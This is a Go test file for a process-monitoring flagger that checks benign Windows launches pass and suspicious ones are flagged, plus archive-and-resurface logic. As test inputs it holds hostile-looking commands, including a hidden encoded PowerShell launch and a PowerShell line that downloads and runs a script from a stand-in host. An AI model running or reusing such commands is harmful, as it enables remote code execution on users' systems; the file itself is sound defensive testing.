package flags

import (
	"strings"
	"testing"

	"lookylook/internal/model"
)

func TestFlagRules(t *testing.T) {
	f := NewFlagger()
	f.Started(ProcStart{Exe: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`, Signed: 1})
	f.Started(ProcStart{Exe: "explorer.exe", Path: `C:\Windows\explorer.exe`, Signed: 1})
	f.Started(ProcStart{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -NoProfile -Command "Get-Date"`, Signed: 1})
	f.Started(ProcStart{Exe: "Discord.exe", Path: `C:\Users\g\AppData\Local\Discord\Discord.exe`, Signed: 1})
	if len(f.List()) != 0 {
		t.Fatalf("false flags: %d", len(f.List()))
	}
	bad := []ProcStart{
		{Exe: "svchost.exe", Path: `C:\Users\g\AppData\Roaming\svchost.exe`, Signed: 2},
		{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -w hidden -enc ` + strings.Repeat("QWxh", 20), Signed: 1},
		{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell "iex (iwr https://x.test/a.ps1)"`, Signed: 1},
		{Exe: "cmd.exe", Path: `C:\Windows\System32\cmd.exe`, Cmd: `cmd /c whoami`, ParentExe: "WINWORD.EXE", Signed: 1},
		{Exe: "free.exe", Path: `C:\Users\g\Downloads\free.exe`, Signed: 2},
	}
	for i, b := range bad {
		f.Started(b)
		if len(f.List()) != i+1 {
			t.Errorf("%d not flagged once: have %d", i, len(f.List()))
		}
	}
}

func TestArchivedFlagReturnsWhenItHappensAgain(t *testing.T) {
	f := NewFlagger()
	raised := 0
	f.emit = func(*model.Flag) { raised++ }
	one := model.Flag{T: 1000, Sev: 2, Rule: "loose", Title: "x.exe ran", Detail: "x"}
	f.add(one)
	id := f.List()[0].ID
	f.Archive([]string{id}, true, 5000)
	f.add(one) // the same launch, read again at start
	if f.List()[0].Arch == 0 || raised != 1 {
		t.Fatal("an old one brought it back")
	}
	one.T = 9000
	f.add(one)
	if x := f.List()[0]; x.Arch != 0 || x.T != 9000 || raised != 2 {
		t.Fatalf("it happened again and stayed away: %+v", x)
	}
	f.Archive([]string{id}, true, 9500)
	f.SetKnown(id, true)
	one.T = 12000
	if f.add(one); f.List()[0].Arch == 0 || raised != 2 {
		t.Fatal("a known one must not be raised again")
	}
}
